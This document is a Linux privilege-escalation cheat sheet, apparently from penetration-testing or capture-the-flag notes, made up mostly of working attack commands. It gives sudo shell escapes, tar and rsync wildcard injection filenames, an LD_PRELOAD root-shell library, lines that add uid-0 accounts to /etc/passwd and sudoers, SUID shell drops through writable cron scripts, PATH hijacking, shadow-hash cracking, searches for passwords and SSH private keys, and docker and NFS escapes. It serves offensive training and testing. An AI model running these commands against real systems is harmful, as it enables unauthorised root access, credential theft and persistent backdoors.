# Linux Privilege Escalation

Privilege escalation starts with enumeration: `id`, `sudo -l`, SUID files, capabilities, cron, writable files, environment, and localhost services. See `enumeration.md` for the full collection pass. This page covers how to turn those findings into root.

Prefer configuration bugs (sudo, SUID, capabilities, cron, writable root-owned files) over kernel exploits: they are faster, cleaner, and less likely to crash the box.

## Quick Triage

```bash
id
sudo -l
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab 2>/dev/null
ls -la /etc/cron* /var/spool/cron* 2>/dev/null
ps auxww
```

## Sudo

Read `sudo -l` carefully. Every allowed command is a potential shell if it can run a shell or read/write a file. Look up the exact binary on [GTFOBins](https://gtfobins.github.io/) and try the matching `sudo` entry.

Common one-liners (only work when the matching binary is allowed by sudoers):

```bash
sudo vim -c ':!/bin/sh'
sudo less /etc/hostname
# inside less: !sh
sudo find / -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo python3 -c 'import os; os.system("/bin/sh")'
sudo perl -e 'exec "/bin/sh";'
sudo env /bin/sh
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

Editors, pagers, interpreters, archive tools, package managers, and network clients are the usual GTFOBins candidates:

```text
vi/vim, nano, ed, less, more, man, awk, perl, python, ruby, php, lua
tar, zip, rsync, git, find, sed, env, timeout, nice, watch
nmap (interactive !sh), ftp, sftp, ssh, docker, kubectl
```

### Wildcard And Argument Injection

If sudo allows a command with a wildcard (`sudo tar *`, `sudo rsync *`, `sudo chown -R user *`), filenames can become options:

```bash
cd /tmp
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > exploit.sh
chmod +x exploit.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
sudo tar -cf /dev/null *
/tmp/rootbash -p
```

Other shapes:

```bash
# sudo rsync with a filename starting with -e
touch -- '-e sh -c "cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash"'
sudo rsync -a *

# sudo command that takes an argument you control as a script/path
sudo /usr/bin/python3 /tmp/script.py
sudo /usr/bin/node /tmp/script.js
sudo /usr/bin/env /bin/sh
```

If a sudo-allowed command references a script or config file that is writable by you, edit it directly.

### Sudo Environment Variables

If `sudo -l` shows `env_keep` including `LD_PRELOAD` or `LD_LIBRARY_PATH`, compile a shared library and load it through an allowed command:

```c
#include <stdio.h>
#include <stdlib.h>

__attribute__((constructor)) void init() {
    setuid(0);
    setgid(0);
    system("/bin/sh -p");
}
```

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/exploit.so /tmp/exploit.c
sudo LD_PRELOAD=/tmp/exploit.so /usr/bin/id
```

Also check for `SETENV` in sudoers: it may allow passing `LD_PRELOAD`, `PYTHONPATH`, `PERL5OPT`, or similar through `sudo -E` or inline environment assignments depending on the command.

### sudoedit

If sudoers allows `sudoedit /path/to/file`, sudo copies that file to a temp file, opens it with your editor as your user, then writes the modified file back as root. That means you can edit a root-owned file you would not normally be able to change:

```bash
sudoedit /etc/sudoers
# add: user ALL=(ALL) NOPASSWD: ALL

sudoedit /etc/passwd
# add a new uid 0 account
```

Also check sudo version for known bugs:

```bash
sudo -V
```

Older sudo may be vulnerable to CVE-2019-14287 (`sudo -u#-1 /bin/bash` when sudoers has `(ALL, !root)`) or CVE-2021-3156 (Baron Samedit, heap overflow in `sudoedit -s`).

## SUID, SGID, And Capabilities

Enumerate and compare with GTFOBins:

```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

Quick GTFOBins examples if the matching binary is SUID:

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
/usr/bin/python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

For custom SUID binaries:

```bash
strings /usr/local/bin/vuln | grep -E 'system|popen|exec|/bin|PATH'
ltrace /usr/local/bin/vuln
strace -f /usr/local/bin/vuln
objdump -d /usr/local/bin/vuln | less
```

Look for:

- A call to `system()`/`popen()`/`exec*()` with a path using a relative command name (PATH hijack) or controlled argument/input (command injection).
- A writable config/script read by the SUID binary.
- A shared library loaded from a writable directory (`ldd`, `strace -e openat`).
- File write primitives (for example appending to `/etc/passwd` or cron files).

Detailed techniques and fixed binaries are in `suid-sgid.md`; capabilities are in `capabilities.md`.

## Cron, Systemd, And Writable Root Scripts

Scheduled jobs running as root are a top escalation path. Check user crontabs, system crontabs, cron spool directories, and systemd timers:

```bash
crontab -l 2>/dev/null
cat /etc/crontab /etc/cron.d/* 2>/dev/null
ls -la /etc/cron* /var/spool/cron* 2>/dev/null
systemctl list-timers --all 2>/dev/null
```

Look for a script/config executed by root that is writable by you, or a directory writable by you that root uses in a job. Example: root runs `/opt/backup/run.sh` every minute and `run.sh` is mode 777 or in a writable group:

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /opt/backup/run.sh
# wait for the job, then:
/tmp/rootbash -p
```

If the job runs a command without an absolute path (or uses PATH from a writable directory), place a fake binary earlier in PATH; if a job uses `tar *` or similar in a writable directory, use wildcard injection.

For hidden/frequent jobs without a cron spool, upload `pspy` to watch process runs. Full details are in `cron.md`.

## Writable System Files

Check writable critical files first with `ls -l`:

```bash
ls -l /etc/passwd /etc/shadow /etc/sudoers /etc/cron* 2>/dev/null
find /etc -writable -type f 2>/dev/null
```

### Writable /etc/passwd

`/etc/passwd` is normally readable by everyone but writable only by root. If it is writable (for example world-writable or via group permission), add a uid 0 user with a known hash:

```bash
openssl passwd -6 pwned
# copy the $6$... output into the new line
echo 'pwned:$6$SALT$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su pwned
```

Older systems may need a DES/MD5 hash:

```bash
openssl passwd -1 pwned
perl -e 'print crypt("pwned", "saltsalt"), "\n"'
```

### Readable Or Writable /etc/shadow

If `/etc/shadow` is readable, crack hashes offline:

```bash
cat /etc/passwd /etc/shadow > /tmp/combined 2>/dev/null
unshadow /etc/passwd /etc/shadow > /tmp/hashes.txt 2>/dev/null
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/hashes.txt
hashcat -m 1800 /tmp/hashes.txt /usr/share/wordlists/rockyou.txt   # sha512crypt
hashcat -m 500  /tmp/hashes.txt /usr/share/wordlists/rockyou.txt   # md5crypt
hashcat -m 3200 /tmp/hashes.txt /usr/share/wordlists/rockyou.txt   # bcrypt
```

Hashcat modes: `500` md5crypt, `1800` sha512crypt, `3200` bcrypt, `7400` sha256crypt. If `/etc/shadow` is writable, replace the root hash with a known password hash and run `su -`.

### Writable /etc/sudoers Or sudoers.d

If any sudoers file is writable, add:

```text
user ALL=(ALL) NOPASSWD: ALL
```

Use `sudo -l` afterward to confirm, then `sudo /bin/sh`.

### Writable Root Scripts And Libraries

Any root-owned script or shared library used by a privileged process that you can modify gives root. Check:

```bash
find / -writable -type f 2>/dev/null | grep -Ev '^/(proc|sys|dev)'
ls -la /etc/ld.so.preload 2>/dev/null
```

## Path Hijacking

If a root-owned SUID binary or cron script runs another command by relative name (for example `system("date")` or `cp ...`), and a directory early in PATH is writable by you, place a malicious binary there. If the SUID program does not reset PATH and the current directory is in PATH, the current directory can be used directly.

```bash
echo -e '#!/bin/sh\n/bin/bash -p' > /tmp/date
chmod +x /tmp/date
export PATH=/tmp:$PATH
/usr/local/bin/suid-binary
```

Note: if `/tmp` is not in the PATH used by root or by the SUID program, create the fake binary inside a writable directory that is in that PATH. For SUID binaries, preserve effective uid with `/bin/sh -p`.

## Credentials And Reuse

Readable secrets often unlock `su`/`ssh` directly or reveal the privesc path:

```bash
find / -name '*.bak' -o -name '*.old' -o -name '.env' 2>/dev/null
cat ~/.bash_history /home/*/.bash_history 2>/dev/null
ls -la /home/*/.ssh 2>/dev/null
cat /home/*/.ssh/id_* 2>/dev/null
grep -RIn --exclude-dir=proc --exclude-dir=sys --exclude-dir=dev \
  -E 'password|passwd|secret|token|api_key' /etc /opt /var/www /home 2>/dev/null | head -n 100
```

Try credentials found in configs, logs, database files, environment variables, or source code against:

```bash
su - root
su - otheruser
ssh -i /home/user/.ssh/id_rsa user@127.0.0.1
```

## Group Memberships And Host Escapes

Some groups grant direct or near-direct root:

```bash
id
```

- **sudo group:** usually can run sudo (check `sudo -l`).
- **docker group:** access to `/var/run/docker.sock` is root-equivalent:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

- **lxd/lxc group:** can create a privileged container with the host filesystem mounted (see `container-escape.md`).
- **disk group:** can read/write raw block devices. Use `lsblk`/`df -h` to find the root device and tools like `debugfs` to edit files on it.
- **shadow group:** can read `/etc/shadow` and crack hashes.
- **adm group:** can read many logs in `/var/log` which may contain credentials.
- **video/render/input:** access to devices may enable screen/keylogging on desktop hosts; less common in CTF containers.

### NFS With no_root_squash

If an NFS export allows `no_root_squash`, root on the attacking machine maps to root on the export. From a host where you have root (or a container you control), mount the share, create a root-owned SUID shell, then run it on the target:

```bash
showmount -e HOST
mkdir -p /tmp/share
mount -t nfs HOST:/export /tmp/share
cp /bin/bash /tmp/share/rootbash
chmod +s /tmp/share/rootbash
# on the target:
/export/rootbash -p
```

## Kernel And Binary Exploits

Use kernel exploits only after misconfiguration paths fail. Identify the exact kernel/distribution first:

```bash
uname -a
cat /etc/os-release
which gcc cc python3 perl
```

Notable Linux kernel / privileged-binary vulnerabilities:

```text
CVE-2016-5195   Dirty COW       kernel race, older 2.6.x/3.x/4.x kernels
CVE-2021-3156   Baron Samedit   sudo 1.8.2-1.8.31p2 / 1.9.0-1.9.5p1 heap overflow
CVE-2021-4034   PwnKit          polkit pkexec SUID local root
CVE-2022-0847   Dirty Pipe      kernel 5.8+ before 5.16.11/5.15.25/5.10.102
CVE-2023-0386   OverlayFS       kernel overlayfs copy-up SUID bug
CVE-2023-2640   GameOver(lay)   Ubuntu overlayfs capabilities bug (also CVE-2023-32629)
```

Check locally with `searchsploit` or `linux-exploit-suggester`, and match the kernel build string before running a public exploit. Compile for the target architecture (`uname -m`) and avoid exploits that panic the kernel.

`PwnKit` check:

```bash
ls -l /usr/bin/pkexec 2>/dev/null
pkexec --version 2>/dev/null
```

If `pkexec` is present and not patched, exploit the SUID root binary directly (do not run it with arguments unless using the exploit).

## Checklist

1. `sudo -l` and GTFOBins for every allowed command; look for wildcards, writable scripts, env_keep.
2. SUID/SGID binaries and capabilities; check GTFOBins and custom binary behavior.
3. Cron/systemd timers and writable root-executed scripts; use `pspy` if needed.
4. Writable `/etc/passwd`, `/etc/shadow`, sudoers, LD_PRELOAD paths, and root scripts.
5. Readable credentials, SSH keys, history, configs, DB files, environment variables.
6. Group memberships (docker, lxd, disk, shadow, adm) and NFS exports.
7. Kernel/sudo/polkit versions and known exploit matches as a last resort.

## References

- [GTFOBins](https://gtfobins.github.io/)
- [HackTricks: Linux Privilege Escalation](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html)
- [PayloadsAllTheThings: Linux Privilege Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Linux%20Privilege%20Escalation)
- [Linux Exploit Suggester](https://github.com/mzet-/linux-exploit-suggester)
- [PEASS-ng / LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [HackTricks: NFS](https://book.hacktricks.wiki/en/network-services-pentesting/2049-pentesting-nfs.html)
